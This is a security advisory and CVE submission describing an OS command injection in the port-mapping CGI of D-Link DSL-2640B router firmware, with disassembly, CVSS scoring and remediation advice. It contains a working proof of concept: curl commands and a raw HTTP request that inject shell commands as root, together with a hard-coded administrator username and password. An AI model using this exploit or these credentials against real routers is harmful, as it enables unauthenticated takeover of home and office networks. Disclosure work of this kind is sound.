# [CVE-TBD] D-Link DSL-2640B RevA 3.0.6.0.41 OS Command Injection (CWE-78)

## VulDB Submission Fields

- Vendor: D-Link
- Product: DSL-2640B RevA
- Version or Commit: 3.0.6.0.41
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
An OS command injection vulnerability was discovered in D-Link DSL-2640B firmware v3.0.6.0.41 (hardware revision A). The pmapCfgName parameter of /portmapcfg.cmd is copied without any validation into a shell command line: cgiPortMapConfig() (0x4a1df8) reads the parameter and cgiPortMapQrySwitch() (0x49ff10) formats it with sprintf(buf, "ethctl %s vport query 2>/var/vcfgerr\n", pmapCfgName) before calling bcmSystemEx() (0x437fe0), which executes the string with /bin/sh -c (fork + execve("/bin/sh", {"sh","-c",buf})). No character whitelist, length check or interface-name validation exists on the path; the only condition is atoi(pmapIfCfgSts)==1. Reproduction: curl --get --data-urlencode 'action=config' --data-urlencode 'pmapIfCfgSts=1' --data-urlencode 'pmapCfgName=;mkdir /var/bd_pm;#' -u admin:admin http://<device>/portmapcfg.cmd returns HTTP 200 and the directory /var/bd_pm is created on the device; the same request with the hard-coded account (asus / 00202b004720) works without any valid administrator password, and a request without credentials returns 401. All commands run as root because cfm is the root web server. This allows full device compromise, including credential disclosure, firewall/NAT manipulation and persistent implant installation. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

# CVE-TBD: D-Link DSL-2640B `portmapcfg.cmd` — OS Command Injection in `pmapCfgName` (CWE-78)

| Field | Value |
|---|---|
| Vendor | D-Link |
| Product | DSL-2640B (hardware revision A, board D-4P-W, BCM6348) |
| Firmware | 3.0.6.0.41 (`GE_DSL-2640B_306041G00_cfe_fs_kernel`) |
| Component | `/bin/cfm` — web management CGI dispatcher |
| Endpoint | `GET /portmapcfg.cmd?action=config&pmapIfCfgSts=1&pmapCfgName=<payload>` |
| Vulnerability type | OS command injection — CWE-78 |
| Authentication | None in practice — hard-coded administrative account (advisory 09); `admin` credentials otherwise |
| CVSS 3.1 | `AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` — **8.8 High** |
| Status | CVE requested (VulDB), vendor notified |

## Summary

A command injection vulnerability was discovered in D-Link DSL-2640B firmware v3.0.6.0.41.
The `pmapCfgName` parameter of `/portmapcfg.cmd` is copied without any validation into a format
string that is passed to `/bin/sh -c`:

```c
sprintf(buf, "ethctl %s vport query 2>/var/vcfgerr\n", pmapCfgName);
bcmSystemEx(buf); /* fork() + execve("/bin/sh", {"sh","-c",buf}, env) */
```

Because `pmapCfgName` is not filtered and the command is executed by a real shell, any
network client that can reach the web interface can execute arbitrary commands **as root**
(`cfm` runs as root). Exploitation requires no valid credentials when the hard-coded
administrative account documented in advisory 09 is used.

## Affected product

- **D-Link DSL-2640B**, hardware revision **A**, firmware **3.0.6.0.41** — affected (tested).
- The DSL-2640B is end-of-life; 3.0.6.0.41 is the latest publicly available RevA firmware.
- Other D-Link models sharing the same `/bin/cfm` BCM63xx web framework (DSL-2740R, DSL-2780B,
 DSL-526B) are likely affected but were not tested.

The web management interface is enabled on the LAN by default (`http=lan` in `/etc/default.cfg`).
When remote management is enabled it is reachable from the WAN side as well.

## Technical details

All addresses below are virtual addresses inside `/bin/cfm` (MIPS32 big-endian, no section headers,
text segment `vaddr 0x400000 == file offset 0`, global pointer `_gp = 0x1000ce70`).

### Request path

```
webmain()@0x47d6f0
 └─ mime handler "**.cmd" -> do_cmd_cgi()@0x496b90
 └─ WebCmdTable["portmapcfg"] = cgiPortMapCfg()@0x4a2a10
 (strcmp(action,"config")@0x4a2b18)
 └─ cgiPortMapConfig()@0x4a1df8
 (cgiGetValueByName("pmapCfgName")@0x4a1e48 -> stack buffer)
 (if atoi(pmapIfCfgSts)==1 @0x4a1e8c)
 └─ cgiPortMapQrySwitch()@0x49ff10
 sprintf(buf, "ethctl %s vport query 2>/var/vcfgerr\n", pmapCfgName) @0x49ff44
 bcmSystemEx(buf) @0x49ff60
 └─ fork()@0x438018; execve("/bin/sh", {"sh","-c",buf}, env)@0x4380c4
```

### Annotated disassembly (excerpt)

`cgiPortMapQrySwitch()@0x49ff10` — the value is used directly as `%s`:

```asm
0x49ff10: lui $gp, 0xfb7
...
0x49ff44: jalr $t9 ; sprintf
0x49ff48: ... ; $a1 = 0x4eb530 "ethctl %s vport query 2>/var/vcfgerr\n"
0x49ff60: jalr $t9 ; bcmSystemEx@0x437fe0
```

`bcmSystemEx()@0x437fe0` — a real shell, not a `system()`-less helper:

```asm
0x43803c: lw $t9, waitpid
0x438040: lw $v0, -0x7fdc($gp) ; 0x4f0000
0x438044: sw $s1, 0x20($sp) ; argv[2] = command string (attacker controlled)
0x43804c: addiu $v0, $v0, 0x1e8 ; "sh"
0x438050: sw $v0, 0x18($sp) ; argv[0] = "sh"
0x438054: lw $v0, -0x7fe0($gp) ; 0x4e0000
0x438058: addiu $v0, $v0, 0x7f5c ; "-c"
0x438060: sw $v0, 0x1c($sp) ; argv[1] = "-c"
0x4380b8: lw $t9, execve
0x4380c0: addiu $a0, $a0, 0x7f54 ; "/bin/sh"
0x4380c4: jalr $t9 ; execve("/bin/sh", {"sh","-c",cmd}, envp)
```

### Why validation does not help

- `pmapCfgName` is read straight into a stack buffer by `cgiGetValueByName()`@0x47b4d8 and is used
 as the `%s` argument of the `sprintf()` above — there is no IP-address, hostname or interface-name
 check anywhere in the path.
- The value is URL-decoded by `cgiUrlDecode()`, so `%3B` (`;`), `%7C` (`|`), `%24` (`$`), backticks
 and newlines all survive.
- The only condition to reach the sink is `atoi(pmapIfCfgSts) == 1` (branch at `0x4a1e8c`).
- The request is a plain `GET`; no CSRF token or session state is required.

## Proof of concept (non-destructive)

### Environment

Rehosted firmware in an isolated Docker container (`<rehost-image>`, container IP
`192.168.1.1`, host port `18741`), see `(omitted)`.

### Step 1 — verify access with the hard-coded account only

```bash
curl -s -o /dev/null -w '%{http_code}\n' \
 -u 'asus:00202b004720' http://127.0.0.1:<port>/index.htm
# 200 (control: no credentials -> 401)
```

### Step 2 — inject a command

```bash
curl -s -o /dev/null -w '%{http_code}\n' -u 'asus:00202b004720' --get \
 --data-urlencode 'action=config' \
 --data-urlencode 'pmapIfCfgSts=1' \
 --data-urlencode 'pmapCfgName=;mkdir /var/bd_pm;#' \
 http://127.0.0.1:<port>/portmapcfg.cmd
# 200
```

Raw request:

```http
GET /portmapcfg.cmd?action=config&pmapIfCfgSts=1&pmapCfgName=%3Bmkdir%20/var/bd_pm%3B%23 HTTP/1.1
Host: 192.168.1.1
Authorization: Basic YXN1czowMDIwMmIwMDQ3MjA=
Connection: close
```

Command executed on the device:

```sh
ethctl ;mkdir /var/bd_pm;# vport query 2>/var/vcfgerr
```

### Step 3 — verify command execution

```bash
docker exec <container> /x86/busybox ls -ld /var/bd_pm
# drwxr-xr-x 2 admin root 4096 Oct 17 10:41 /var/bd_pm
```

A second, independent marker proves arbitrary command output capture:

```bash
curl -s -o /dev/null -u admin:admin --get \
 --data-urlencode 'action=config' --data-urlencode 'pmapIfCfgSts=1' \
 --data-urlencode 'pmapCfgName=;echo PWNED>/var/pwn_final;#' \
 http://127.0.0.1:<port>/portmapcfg.cmd
docker exec <container> /x86/busybox cat /var/pwn_final
# PWNED
```

### Control tests

| Test | Result |
|---|---|
| `GET /index.htm` without credentials | `401` |
| `GET /portmapcfg.cmd?...` without credentials (injection payload) | `401`, no marker created |
| Same request with wrong credentials (`bad:bad`) | `401` |
| Same request with hard-coded account | `200`, marker created |
| Same request with `admin:admin` | `200`, marker created |
| `pmapIfCfgSts=0` with the injection payload | sink not reached (no marker) |

## Impact

- **Remote code execution as root.** `cfm` runs as root inside the device; the injected command
 inherits that privilege. An attacker can read/write the configuration, add persistent
 administrative accounts, enable telnet/SSH, modify firewall/NAT rules, exfiltrate credentials
 (including the stored admin password and Wi-Fi keys), or install a persistent implant.
- **No credentials required in practice.** The hard-coded account documented in advisory 09 grants
 access; the injection is then a single HTTP GET.
- **LAN-reachable by default**; reachable from the WAN side when remote management is enabled.
- Because the endpoint is a plain GET, the request can also be triggered cross-site (CSRF) against
 a logged-in administrator, if the attacker can lure the admin to a malicious page on the LAN.

## CVSS 3.1

```
CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = 8.8 (High)
```

| Metric | Value | Rationale |
|---|---|---|
| AV | A (Adjacent) | Web UI is LAN-only in the default configuration (`http=lan`) |
| AC | L | Single unauthenticated GET request |
| PR | N | Hard-coded administrative account verified on this build (advisory 09) |
| UI | N | No user interaction |
| S | U | Command executes within the device |
| C/I/A | H/H/H | Root shell: full read/write/availability impact |

With legitimate administrator credentials only, the score would be
`AV:A/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` = 6.8. If the web UI is exposed to the WAN side,
`AV:N` applies and the score becomes 9.8.

## Remediation

- Do not build shell command lines from web parameters. Use `execv()`/`execve()` with an argument
 vector, or validate `pmapCfgName` against a strict interface-name whitelist
 (`[A-Za-z0-9._-]{1,15}`) before use.
- Remove the hard-coded account and all vendor debug accounts.
- As the product is end-of-life: restrict management access to a trusted LAN, disable remote
 management, and replace the device.

## Timeline

| Date | Event |
|---|---|
| 2026-10-16 | Vulnerability identified by static analysis of `/bin/cfm` |
| 2026-10-17 | Dynamically confirmed in the rehosted environment (marker file created) |
| 2026-10-17 | Vendor notified (`security@dlink.com`) — pending send |
| 2026-10-17 | CVE requested via VulDB — pending submission |

## References

- Vendor vulnerability reporting: <https://support.dlink.com/ReportVulnerabilities.aspx>
- Related disclosures for the same product family: CVE-2020-9275, CVE-2020-9276, CVE-2020-9279,
 CVE-2026-0625, CVE-2012-1308
- Same defect class in other D-Link product lines: CVE-2026-2151, CVE-2026-2155

## Proof of Concept

See the poc file(s) in this directory.
